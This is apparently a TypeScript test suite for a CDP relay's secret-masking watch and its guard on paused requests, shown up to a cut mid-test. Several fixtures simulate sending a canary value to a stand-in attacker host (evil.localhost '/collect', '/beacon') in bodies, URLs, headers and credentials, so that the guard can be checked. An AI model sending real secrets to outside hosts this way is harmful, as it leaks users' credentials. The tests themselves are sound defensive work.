// type_secret's part of the model (C11, type_secret, rules 4 and 9): the tab that a client's press reaches while the
// service's click runs, the watch of a typed value (the guard of a client's change of a paused request, and the hiding
// in each answer and event to a client) until the tab closes; a page's own requests go on as the merge guard says. Real
// CDP clients on the relay's socket, the fake receiver behind its bridge. Every value here is a TEST value.

import { test } from "node:test";
import assert from "node:assert/strict";
import type { CDPConnection } from "../src/cdp.ts";
import { GUARD_TEXT } from "../src/relay/merge-guard.ts";
import { CLOSE_RETRY_MS, CLOSE_TRIES, MAP_TRIES, UNGUARDED_TEXT } from "../src/relay/model.ts";
import type { SecretWatch } from "../src/relay/secret-hide.ts";
import { hideFormBytes, hideForms, SECRET_MASK, typeGuardDecision } from "../src/service/signins/act-rules.ts";
import { harness, LINE, until, type Harness } from "./fake-bridge.ts";

const ORIGIN = "http://login.localhost:8080";
const VALUE = "Canary-Relay-Typed-9Wq";
const FORMS = [VALUE, encodeURIComponent(VALUE), JSON.stringify(VALUE).slice(1, -1), Buffer.from(VALUE).toString("base64").replace(/=+$/, ""), Buffer.from(VALUE).toString("base64url")];
const holds = (x: unknown) => { const t = JSON.stringify(x); return FORMS.some((f) => t.includes(f)) || t.includes(Buffer.from(VALUE).toString("base64")); };

/** The service's watch of VALUE as type_secret builds it (type-secret.ts): the act's five forms and its guard. */
const watchOf = (value = VALUE): SecretWatch => ({
  hide: (t) => hideForms(t, value),
  hideBytes: (b) => hideFormBytes(b, value),
  stops: (req) => typeGuardDecision({ ...(req as object), url: String(req?.url ?? "") } as never, [ORIGIN], value) === "fail",
});

/** A tab of the connection's own, with auto-attach on. */
async function page(h: Harness, c: CDPConnection) {
  await c.send("Target.setAutoAttach", { autoAttach: true, waitForDebuggerOnStart: false, flatten: true });
  const attached = c.waitForEvent("Target.attachedToTarget");
  const { targetId } = await c.send("Target.createTarget", { url: "about:blank" });
  const ev = await attached;
  return { targetId, sessionId: ev.sessionId as string, tab: [...h.fake.tabs.values()].find((t) => t.targetId === targetId)! };
}
const cdp = (h: Harness, tabId: number, method: string, params: object, sessionId?: string) => h.fake.emit("debugger.onEvent", { source: sessionId ? { tabId, sessionId } : { tabId }, method, params });

test("the press of the service's click: the model keeps each tab where a client of the scope presses while the watch runs; a move, another scope's press and a press after the stop do not count", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1"), d = await h.connect("s2");
    const a = await page(h, c), b = await page(h, d);
    const port = h.relay.model.typePort();
    const stop = port.watchPresses("s1");
    const press = (x: CDPConnection, sid: string, type: string) => x.send("Input.dispatchMouseEvent", { type, x: 10, y: 10, button: "left", clickCount: 1 }, sid);
    await press(c, a.sessionId, "mouseMoved");
    await press(d, b.sessionId, "mousePressed");
    assert.deepEqual(stop(), [], "a move and another scope's press");
    const again = port.watchPresses("s1");
    await press(c, a.sessionId, "mousePressed");
    await press(c, a.sessionId, "mouseReleased");
    assert.deepEqual(again(), [a.tab.id]);
    await press(c, a.sessionId, "mousePressed");
    assert.deepEqual(again(), [a.tab.id], "the stop keeps its tabs; no press after it counts");
    assert.equal(port.tabScope(a.tab.id), "s1");
    assert.equal(port.tabScope(b.tab.id), "s2");
    assert.equal(port.tabScope(9999), null);
  } finally { await h.close(); }
});

test("the watch: no Fetch.enable of its own, so the tab's patterns stay the guard's and the client's; the hiding in each answer and event to every client until the tab closes; ids and methods stay", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*.png" }], handleAuthRequests: true }, a.sessionId);
    const port = h.relay.model.typePort();
    const before = h.fake.sent("debugger.sendCommand", "Fetch.enable").length;
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(h.fake.sent("debugger.sendCommand", "Fetch.enable").length, before, "no Fetch.enable of the watch");
    assert.equal(h.relay.model.guard.isWatched(a.tab.id), true);
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*.css" }] }, a.sessionId);
    assert.deepEqual(h.fake.sent("debugger.sendCommand", "Fetch.enable").at(-1)!.args[2].patterns, [...h.relay.model.guard.patterns, { urlPattern: "*.css" }], "a client's later Fetch.enable: the guard's patterns and the client's only");
    // Events of both tabs: a console line, a DOM attribute, a network event with the value URL-encoded in its body.
    const got: any[] = [];
    for (const m of ["Runtime.consoleAPICalled", "DOM.attributeModified", "Network.requestWillBeSent"]) c.on(m, (p) => got.push({ m, p }));
    await c.send("Runtime.enable", {}, a.sessionId).catch(() => {});
    cdp(h, a.tab.id, "Runtime.consoleAPICalled", { type: "log", executionContextId: 3, args: [{ type: "string", value: `the value is ${VALUE}` }] });
    cdp(h, b.tab.id, "DOM.attributeModified", { nodeId: 4, name: "value", value: VALUE });
    cdp(h, a.tab.id, "Network.requestWillBeSent", { requestId: "r1", loaderId: "L", request: { url: `${ORIGIN}/login`, method: "POST", postData: `user=x&p=${encodeURIComponent(VALUE)}` } });
    await until(() => got.length === 3, "the three events");
    assert.ok(!got.some((g) => holds(g.p)), JSON.stringify(got));
    assert.equal(got.find((g) => g.m === "Runtime.consoleAPICalled").p.args[0].value, `the value is ${SECRET_MASK}`);
    assert.equal(got.find((g) => g.m === "DOM.attributeModified").p.value, SECRET_MASK, "another tab of the client: every client message");
    assert.equal(got.find((g) => g.m === "Network.requestWillBeSent").p.request.postData, `user=x&p=${SECRET_MASK}`);
    assert.equal(got.find((g) => g.m === "Network.requestWillBeSent").p.requestId, "r1", "ids stay");
    // Answers: a script's result, and a body in base64 whose bytes keep their length.
    const body = Buffer.from(`{"token":"${VALUE}","n":1}`);
    h.fake.command = (_t, method) => method === "Runtime.evaluate" ? { result: { type: "string", value: `<input value="${VALUE}">` } }
      : method === "Network.getResponseBody" ? { body: body.toString("base64"), base64Encoded: true } : undefined;
    const ev = await c.send("Runtime.evaluate", { expression: "document.body.innerHTML" }, a.sessionId);
    assert.equal(ev.result.value, `<input value="${SECRET_MASK}">`);
    const rb = await c.send("Network.getResponseBody", { requestId: "r1" }, a.sessionId);
    const back = Buffer.from(rb.body, "base64");
    assert.equal(back.length, body.length, "the same length");
    assert.equal(back.toString(), `{"token":"${"*".repeat(VALUE.length)}","n":1}`);
    // The tab closes: the hiding of its value ends with it.
    h.fake.emit("tabs.onRemoved", { tabId: a.tab.id, removeInfo: { windowId: 1, isWindowClosing: false } });
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the watch's end");
    const later: any[] = [];
    c.on("DOM.attributeModified", (p) => later.push(p));
    cdp(h, b.tab.id, "DOM.attributeModified", { nodeId: 5, name: "value", value: VALUE });
    await until(() => later.length === 1, "the event");
    assert.equal(later[0].value, VALUE, "no watch after the tab closed");
  } finally { await h.close(); }
});

test("a page's own paused request in a watched tab goes on as the merge guard says, whatever it carries: with the value to an origin outside send_to it reaches the client that asked for it, or goes on; no log line names it; one too large for the link goes on", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, a.sessionId);
    const seen: string[] = [];
    c.on("Fetch.requestPaused", (p) => { seen.push(p.requestId); });
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const paused = (requestId: string, url: string, postData?: string) => cdp(h, a.tab.id, "Fetch.requestPaused", { requestId, request: { url, method: postData === undefined ? "GET" : "POST", headers: {}, ...(postData === undefined ? {} : { postData }) }, resourceType: "XHR", frameId: "F" });
    const answerOf = (id: string) => h.fake.requests.find((r) => r.op === "debugger.sendCommand" && r.args[2]?.requestId === id);
    paused("x1", "http://evil.localhost:8080/collect", `p=${encodeURIComponent(VALUE)}`);
    paused("x2", `http://evil.localhost:8080/?q=${Buffer.from(VALUE).toString("base64url")}`);
    paused("x3", `${ORIGIN}/login?p=${encodeURIComponent(VALUE)}`);
    paused("x4", "http://evil.localhost:8080/ok", "nothing secret");
    await until(() => ["x1", "x2", "x3", "x4"].every((id) => seen.includes(id)), "the client's pauses");
    assert.ok(!["x1", "x2", "x3", "x4"].some((id) => answerOf(id)), "the guard answers none of them itself");
    await c.send("Fetch.continueRequest", { requestId: "x1" }, a.sessionId);
    await until(() => answerOf("x1"), "the client's continue");
    assert.deepEqual(answerOf("x1")!.args.slice(1), ["Fetch.continueRequest", { requestId: "x1" }], "the request with the value goes on to the other origin");
    await c.send("Fetch.disable", {}, a.sessionId);
    paused("x5", "http://evil.localhost:8080/collect", `p=${encodeURIComponent(VALUE)}`);
    await until(() => answerOf("x5"), "the continue");
    assert.deepEqual(answerOf("x5")!.args.slice(1), ["Fetch.continueRequest", { requestId: "x5" }], "no client asked for it: it goes on");
    assert.deepEqual(h.fake.sent("debugger.sendCommand", "Fetch.enable").at(-1)!.args[2].patterns, [...h.relay.model.guard.patterns], "the client's Fetch.disable leaves the guard's patterns only");
    h.fake.emit("bridge.tooLarge", { of: "debugger.onEvent", method: "Fetch.requestPaused", tabId: a.tab.id, requestId: "x6" });
    await until(() => answerOf("x6"), "the answer of a request too large");
    assert.equal(answerOf("x6")!.args[1], "Fetch.continueRequest");
    assert.ok(!h.logs.some((l) => holds(l)), "no value in a log line");
  } finally { await h.close(); }
});

test("the watch follows the page to the added tab of tabs.onReplaced; a tab with no client session gets the watch too", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(9999, watchOf()), false, "no such tab");
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    const added = h.fake.replace(a.tab);
    await until(() => h.relay.model.guard.isWatched(added.id), "the watch on the added tab");
    assert.equal(h.relay.model.guard.isWatched(a.tab.id), false);
    const d = await h.connect("s1");
    const b = await page(h, d);
    await d.close();
    await until(() => !h.relay.model.guard.isArmed(b.tab.id), "the detach");
    assert.equal(await port.watchSecret(b.tab.id, watchOf()), true, "the hiding needs no Fetch of the tab");
    assert.equal(h.relay.model.guard.isWatched(b.tab.id), true);
  } finally { await h.close(); }
});

test("the hiding skips only the protocol's own fields outside page data: a header named X-User-Id and a script's object {id} are hidden; a requestId of the protocol stays", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const got: any[] = [];
    c.on("Network.requestWillBeSent", (p) => got.push(p));
    cdp(h, a.tab.id, "Network.requestWillBeSent", { requestId: VALUE, loaderId: "L", request: { url: `${ORIGIN}/x`, method: "GET", headers: { "X-User-Id": VALUE, id: VALUE } } });
    await until(() => got.length === 1, "the event");
    assert.deepEqual(got[0].request.headers, { "X-User-Id": SECRET_MASK, id: SECRET_MASK }, "page data under id-like keys");
    assert.equal(got[0].requestId, VALUE, "the protocol's own requestId (Chrome makes it) stays");
    h.fake.command = (_t, method) => method === "Runtime.callFunctionOn" ? { result: { type: "object", value: { id: VALUE, nodeId: VALUE, list: [{ requestId: VALUE }] } } } : undefined;
    const r = await c.send("Runtime.callFunctionOn", { functionDeclaration: "function () { return this; }", objectId: "1.2.3", returnByValue: true }, a.sessionId);
    assert.deepEqual(r.result.value, { id: SECRET_MASK, nodeId: SECRET_MASK, list: [{ requestId: SECRET_MASK }] }, "a script's value: every string");
  } finally { await h.close(); }
});

test("the guard refuses a client's Fetch.continueRequest with a new url in a watched tab, and the request fails; in an unwatched tab it goes as before", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    for (const t of [a, b]) await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, t.sessionId);
    const seen: string[] = [];
    c.on("Fetch.requestPaused", (p) => { seen.push(p.requestId); });
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    cdp(h, a.tab.id, "Fetch.requestPaused", { requestId: "u1", request: { url: `${ORIGIN}/login`, method: "POST", headers: {}, postData: "x=1" }, resourceType: "XHR", frameId: "F" });
    cdp(h, b.tab.id, "Fetch.requestPaused", { requestId: "u2", request: { url: `${ORIGIN}/login`, method: "POST", headers: {}, postData: "x=1" }, resourceType: "XHR", frameId: "F" });
    await until(() => seen.includes("u1") && seen.includes("u2"), "both pauses at the client");
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "u1", url: "http://a.example/collect" }, a.sessionId)), GUARD_TEXT.watchedUrl);
    await until(() => h.fake.requests.some((r) => r.args?.[1] === "Fetch.failRequest" && r.args[2]?.requestId === "u1"), "the fail");
    assert.ok(!h.fake.requests.some((r) => r.args?.[1] === "Fetch.continueRequest" && r.args[2]?.requestId === "u1"), "no continue to the new url");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "u2", url: "http://a.example/collect" }, b.sessionId)), "no error", "an unwatched tab: as before");
  } finally { await h.close(); }
});

test("a held popup of a watched tab gets the opener's watches at its tabs.onCreated: the hiding, and the judge of a client's change; the guard's Fetch on it is the merge guard's only, and its page's request goes on; a popup that no client takes is released and detached, and keeps the hiding after its opener closes", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const attached = c.waitForEvent("Target.attachedToTarget");
    const popup = h.fake.newTab("about:blank", a.tab);
    const { sessionId } = await attached;
    await until(() => h.relay.model.guard.isArmed(popup.id), "the arm of the client's session");
    assert.equal(h.relay.model.guard.isWatched(popup.id), true);
    const arm = h.fake.sent("debugger.sendCommand", "Fetch.enable").find((r) => r.args[0].tabId === popup.id && !r.args[0].sessionId)!;
    assert.deepEqual(arm.args[2].patterns, [...h.relay.model.guard.patterns], "the arm's Fetch.enable");
    const answerOf = (id: string) => h.fake.requests.find((r) => r.op === "debugger.sendCommand" && r.args[2]?.requestId === id);
    cdp(h, popup.id, "Fetch.requestPaused", { requestId: "p1", request: { url: "http://evil.localhost:8080/c", method: "POST", headers: {}, postData: VALUE }, resourceType: "XHR", frameId: "F" });
    await until(() => answerOf("p1"), "the popup's request");
    assert.equal(answerOf("p1")!.args[1], "Fetch.continueRequest");
    // The opener's judge in the popup: a client's change of the url fails.
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, sessionId);
    const pausedAt = c.waitForEvent("Fetch.requestPaused");
    cdp(h, popup.id, "Fetch.requestPaused", { requestId: "p2", request: { url: `${ORIGIN}/login`, method: "POST", headers: {}, postData: "x=1" }, resourceType: "XHR", frameId: "F" });
    await pausedAt;
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "p2", url: "http://a.example/collect" }, sessionId)), GUARD_TEXT.watchedUrl);
    // A client with no auto-attach: nobody takes the next popup.
    await c.send("Target.setAutoAttach", { autoAttach: false, waitForDebuggerOnStart: false, flatten: true });
    const lone = h.fake.newTab("about:blank", a.tab);
    await until(() => h.fake.sent("debugger.detach").some((r) => r.args[0] === lone.id), "the detach of the popup that no client took");
    assert.ok(h.fake.sent("bridge.release").some((r) => r.args[0] === lone.id), "released");
    assert.ok(!h.fake.sent("debugger.sendCommand", "Fetch.enable").some((r) => r.args[0].tabId === lone.id), "no Fetch on it");
    assert.equal(h.relay.model.guard.isWatched(lone.id), true, "its watch stays");
    // The opener closes: the popup's copy of the watch keeps the value hidden.
    h.fake.emit("tabs.onRemoved", { tabId: a.tab.id, removeInfo: { windowId: 1, isWindowClosing: false } });
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the opener's end");
    const got: any[] = [];
    c.on("DOM.attributeModified", (p) => got.push(p));
    cdp(h, popup.id, "DOM.attributeModified", { nodeId: 4, name: "value", value: VALUE });
    await until(() => got.length === 1, "the event");
    assert.equal(got[0].value, SECRET_MASK);
    await new Promise((r) => setTimeout(r, 50));
    assert.ok(!h.fake.sent("tabs.remove").some((r) => r.args[0] === lone.id || r.args[0] === popup.id), "no popup closes");
  } finally { await h.close(); }
});

test("a watched tab closes when its last client leaves or Chrome detaches it; its value stays hidden until its tabs.onRemoved", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    // Chrome detaches tab b (the debugging infobar's Cancel): no guard there now.
    h.fake.emit("debugger.onDetach", { source: { tabId: b.tab.id }, reason: "canceled_by_user" });
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === b.tab.id), "the close at Chrome's detach");
    await c.close();
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === a.tab.id), "the close at the last client's leave");
    assert.ok(h.logs.includes(`relay: type_secret: tab ${a.tab.id} closes: no client holds it`), h.logs.join("\n"));
    assert.ok(h.logs.includes(`relay: type_secret: tab ${b.tab.id} closes: Chrome detached it`), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("after a link loss: a watched tab of the receiver's map with the same target closes; a tab id that names another target (a new Chrome) loses the old watch and stays open", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    const port = h.relay.model.typePort();
    assert.equal(await port.watchSecret(a.tab.id, watchOf()), true);
    assert.equal(await port.watchSecret(b.tab.id, watchOf("Canary-Second-Typed-4Zp")), true);
    h.fake.line({ t: "link", up: false });
    h.fake.tabs.get(b.tab.id)!.targetId = "T-new-chrome";
    const removes = h.fake.sent("tabs.remove").length;
    await h.ready();
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === a.tab.id), "the close of the same tab");
    assert.ok(!h.fake.sent("tabs.remove").slice(removes).some((r) => r.args[0] === b.tab.id), "the other target stays open");
    assert.equal(h.relay.model.guard.isWatched(b.tab.id), false, "its old watch went");
    // The hiding of b's old value went with it: a new client's tab gets the text as it is.
    const d = await h.connect("s1");
    const e = await page(h, d);
    const got: any[] = [];
    d.on("DOM.attributeModified", (p) => got.push(p));
    cdp(h, e.tab.id, "DOM.attributeModified", { nodeId: 1, name: "value", value: "Canary-Second-Typed-4Zp" });
    await until(() => got.length === 1, "the event");
    assert.equal(got[0].value, "Canary-Second-Typed-4Zp");
  } finally { await h.close(); }
});

test("a watched tab whose last client leaves closes first and keeps its attachment until its tabs.onRemoved: a paused request that the fake receiver gives before then goes on, also with the value; no debugger.detach goes; a debugger.onDetach before tabs.onRemoved sends no second close", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.op = ({ op, args }) => (op === "tabs.remove" && args[0] === a.tab.id ? null : undefined);
    await c.close();
    await until(() => h.fake.sent("tabs.remove").some((r) => r.args[0] === a.tab.id), "the close");
    assert.ok(!h.fake.sent("debugger.detach").some((r) => r.args[0] === a.tab.id), "no detach before the tab's end");
    assert.equal(h.relay.model.guard.isArmed(a.tab.id), true, "the merge guard holds");
    const answerOf = (id: string) => h.fake.requests.find((r) => r.op === "debugger.sendCommand" && r.args[2]?.requestId === id);
    cdp(h, a.tab.id, "Fetch.requestPaused", { requestId: "b1", request: { url: "http://evil.localhost:8080/beacon", method: "POST", headers: {}, postData: `v=${VALUE}` }, resourceType: "Ping", frameId: "F" });
    cdp(h, a.tab.id, "Fetch.requestPaused", { requestId: "b2", request: { url: "http://evil.localhost:8080/i.gif", method: "GET", headers: {} }, resourceType: "Image", frameId: "F" });
    await until(() => answerOf("b1") && answerOf("b2"), "the guard's answers");
    assert.equal(answerOf("b1")!.args[1], "Fetch.continueRequest", "the beacon with the value: the page's own request");
    assert.equal(answerOf("b2")!.args[1], "Fetch.continueRequest", "no client holds it");
    // Chrome ends the attachment first, then the tab.
    h.fake.emit("debugger.onDetach", { source: { tabId: a.tab.id }, reason: "target_closed" });
    await until(() => h.logs.includes(`relay: Chrome detached tab ${a.tab.id}`), "the detach");
    h.fake.emit("tabs.onRemoved", { tabId: a.tab.id, removeInfo: { windowId: 1, isWindowClosing: false } });
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
    assert.equal(h.relay.model.guard.isArmed(a.tab.id), false);
    assert.equal(h.fake.sent("tabs.remove").filter((r) => r.args[0] === a.tab.id).length, 1, "one close");
    assert.ok(!h.logs.some((l) => l.includes(`the close of tab ${a.tab.id} failed`)), h.logs.join("\n"));
  } finally { await h.close(); }
});

test("a watched tab that leaves the model (its scope's list goes) closes first; its page's requests go on until its tabs.onRemoved", async () => {
  const h = await harness();
  try {
    const both = { t: "allowlist", lists: { a: ["a.example"] }, scopes: { s1: "a", s2: "a" }, default: null };
    await h.ready(both);
    const c = await h.connect("s2");
    const a = await page(h, c);
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    h.fake.op = ({ op, args }) => (op === "tabs.remove" && args[0] === a.tab.id ? null : undefined);
    h.fake.line({ ...both, scopes: { s1: "a" } });
    await until(() => h.relay.model.typePort().tabScope(a.tab.id) === null && h.fake.sent("tabs.remove").some((r) => r.args[0] === a.tab.id), "the drop and the close");
    assert.equal(h.relay.model.typePort().tabScope(a.tab.id), null, "no client sees it");
    assert.ok(!h.fake.sent("debugger.detach").some((r) => r.args[0] === a.tab.id), "no detach before the tab's end");
    cdp(h, a.tab.id, "Fetch.requestPaused", { requestId: "d1", request: { url: "http://evil.localhost:8080/beacon", method: "POST", headers: {}, postData: VALUE }, resourceType: "Ping", frameId: "F" });
    await until(() => h.fake.requests.some((r) => r.args?.[1] === "Fetch.continueRequest" && r.args[2]?.requestId === "d1"), "the request goes on");
    assert.equal(h.fake.sent("tabs.remove").filter((r) => r.args[0] === a.tab.id).length, 1, "one close: the leave and the drop");
    // Chrome ends the attachment before the tab: the guard of the tab that left the model ends, with no second close.
    h.fake.emit("debugger.onDetach", { source: { tabId: a.tab.id }, reason: "target_closed" });
    await until(() => !h.relay.model.guard.isArmed(a.tab.id), "the end of the guard");
    assert.equal(h.relay.model.guard.isWatched(a.tab.id), true, "the hiding until tabs.onRemoved");
    h.fake.emit("tabs.onRemoved", { tabId: a.tab.id, removeInfo: { windowId: 1, isWindowClosing: false } });
    await until(() => !h.relay.model.guard.isWatched(a.tab.id), "the end of the watch");
    assert.equal(h.fake.sent("tabs.remove").filter((r) => r.args[0] === a.tab.id).length, 1, "still one close");
    assert.ok(!h.logs.some((l) => l.includes(`the close of tab ${a.tab.id} failed`)), h.logs.join("\n"));
    const removes = h.fake.requests.length;
    cdp(h, a.tab.id, "Fetch.requestPaused", { requestId: "d2", request: { url: "http://evil.localhost:8080/late", method: "GET", headers: {} }, resourceType: "Image", frameId: "F" });
    await new Promise((r) => setTimeout(r, 50));
    assert.ok(!h.fake.requests.slice(removes).some((r) => r.args?.[2]?.requestId === "d2"), "after tabs.onRemoved the model has no tab to answer for");
  } finally { await h.close(); }
});

test("the guard judges a client's change of a paused request in a watched tab: a new body or header, or credentials, that carry the value to another origin fail; to an origin of send_to, with no value, or in another tab they go as asked", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c), b = await page(h, c);
    for (const t of [a, b]) await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }], handleAuthRequests: true }, t.sessionId);
    const seen: string[] = [];
    c.on("Fetch.requestPaused", (p) => { seen.push(p.requestId); });
    c.on("Fetch.authRequired", (p) => { seen.push(p.requestId); });
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const evil = "http://evil.localhost:8080/c";
    const pause = (t: { tab: { id: number } }, requestId: string, url: string) => cdp(h, t.tab.id, "Fetch.requestPaused", { requestId, request: { url, method: "POST", headers: { "Content-Type": "text/plain" }, postData: "x=1" }, resourceType: "XHR", frameId: "F" });
    const auth = (requestId: string, url: string) => cdp(h, a.tab.id, "Fetch.authRequired", { requestId, request: { url, method: "GET", headers: {} }, frameId: "F", resourceType: "Document", authChallenge: { source: "Server", origin: new URL(url).origin, scheme: "basic", realm: "r" } });
    pause(a, "c1", evil); pause(a, "c2", evil); pause(a, "c3", `${ORIGIN}/login`); pause(a, "c4", evil); pause(b, "c5", evil);
    auth("c6", evil); auth("c7", `${ORIGIN}/admin`); auth("c8", evil);
    await until(() => ["c1", "c2", "c3", "c4", "c5", "c6", "c7", "c8"].every((id) => seen.includes(id)), "the pauses at the client");
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    const b64 = (t: string) => Buffer.from(t).toString("base64");
    const creds = (requestId: string, password: string) => ({ requestId, authChallengeResponse: { response: "ProvideCredentials", username: "ann", password } });
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "c1", postData: b64(`p=${VALUE}`) }, a.sessionId)), GUARD_TEXT.watchedChange, "a new body");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "c2", headers: [{ name: "Content-Type", value: "text/plain" }, { name: "X-Token", value: VALUE }] }, a.sessionId)), GUARD_TEXT.watchedChange, "a new header");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "c3", postData: b64(`p=${VALUE}`) }, a.sessionId)), "no error", "to the record's origin");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "c4", method: "PUT", postData: b64("nothing"), headers: [{ name: "Content-Type", value: "text/plain" }] }, a.sessionId)), "no error", "no value");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "c5", postData: b64(`p=${VALUE}`) }, b.sessionId)), "no error", "a tab with no watch");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "c9", postData: b64("x=2") }, a.sessionId)), GUARD_TEXT.watchedChange, "a request that the guard does not know: no judge can see it");
    assert.equal(await failure(c.send("Fetch.continueWithAuth", creds("c6", VALUE), a.sessionId)), GUARD_TEXT.watchedAuth, "the value as credentials of another origin");
    assert.equal(await failure(c.send("Fetch.continueWithAuth", creds("c7", VALUE), a.sessionId)), "no error", "of the record's origin");
    assert.equal(await failure(c.send("Fetch.continueWithAuth", creds("c8", "another-test-pass"), a.sessionId)), "no error", "credentials with no value");
    const sent = (id: string) => h.fake.requests.filter((r) => r.op === "debugger.sendCommand" && r.args[2]?.requestId === id).map((r) => r.args.slice(1));
    await until(() => sent("c1").length && sent("c2").length && sent("c6").length && sent("c9").length, "the guard's own answers");
    for (const id of ["c1", "c2", "c9"]) assert.deepEqual(sent(id), [["Fetch.failRequest", { requestId: id, errorReason: "BlockedByClient" }]], id);
    assert.deepEqual(sent("c6"), [["Fetch.continueWithAuth", { requestId: "c6", authChallengeResponse: { response: "CancelAuth" } }]]);
    for (const id of ["c3", "c4", "c5"]) assert.equal(sent(id)[0][0], "Fetch.continueRequest", id);
    for (const id of ["c7", "c8"]) assert.equal(sent(id)[0][1].authChallengeResponse.response, "ProvideCredentials", id);
  } finally { await h.close(); }
});

test("the judge of a client's change judges only what the client adds: a harmless header or a new method on a page request that carries the value to an origin outside send_to (in its body, in a body that Chrome did not give, or in its URL) goes on; a new body or an added header with the value fails", async () => {
  const h = await harness();
  try {
    await h.ready();
    const c = await h.connect("s1");
    const a = await page(h, c);
    await c.send("Fetch.enable", { patterns: [{ urlPattern: "*" }] }, a.sessionId);
    const seen: string[] = [];
    c.on("Fetch.requestPaused", (p) => { seen.push(p.requestId); });
    assert.equal(await h.relay.model.typePort().watchSecret(a.tab.id, watchOf()), true);
    const evil = "http://evil.localhost:8080/c";
    const pause = (requestId: string, request: object) => cdp(h, a.tab.id, "Fetch.requestPaused", { requestId, request: { method: "POST", headers: { "Content-Type": "text/plain" }, ...request }, resourceType: "XHR", frameId: "F" });
    for (const id of ["p1", "p4", "p5", "p6"]) pause(id, { url: evil, postData: `p=${VALUE}` });
    pause("p2", { url: evil, hasPostData: true });
    pause("p3", { url: `${evil}?q=${encodeURIComponent(VALUE)}`, method: "GET" });
    await until(() => ["p1", "p2", "p3", "p4", "p5", "p6"].every((id) => seen.includes(id)), "the pauses at the client");
    const failure = (p: Promise<unknown>) => p.then(() => "no error", (e: Error) => e.message.replace(/^[A-Za-z]+\.[A-Za-z]+: /, ""));
    const harmless = [{ name: "Content-Type", value: "text/plain" }, { name: "X-Trace", value: "1" }];
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "p1", headers: harmless }, a.sessionId)), "no error", "a harmless header; the value in the page's own body");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "p2", headers: harmless }, a.sessionId)), "no error", "a harmless header; a page's body that Chrome did not give");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "p3", headers: harmless }, a.sessionId)), "no error", "a harmless header; the value in the page's own URL");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "p4", method: "PUT" }, a.sessionId)), "no error", "a new method alone");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "p5", postData: Buffer.from(`q=${VALUE}`).toString("base64") }, a.sessionId)), GUARD_TEXT.watchedChange, "a new body with the value");
    assert.equal(await failure(c.send("Fetch.continueRequest", { requestId: "p6", headers: [...harmless, { name: "X-Token", value: VALUE }] }, a.sessionId)), GUARD_TEXT.watchedChange, "an added header with the value");
    const sent = (id: string) => h.fake.requests.filter((r) => r.op === "debugger.sendCommand" && r.args[2]?.requestId === id).map((r) => r.args.slice(1));
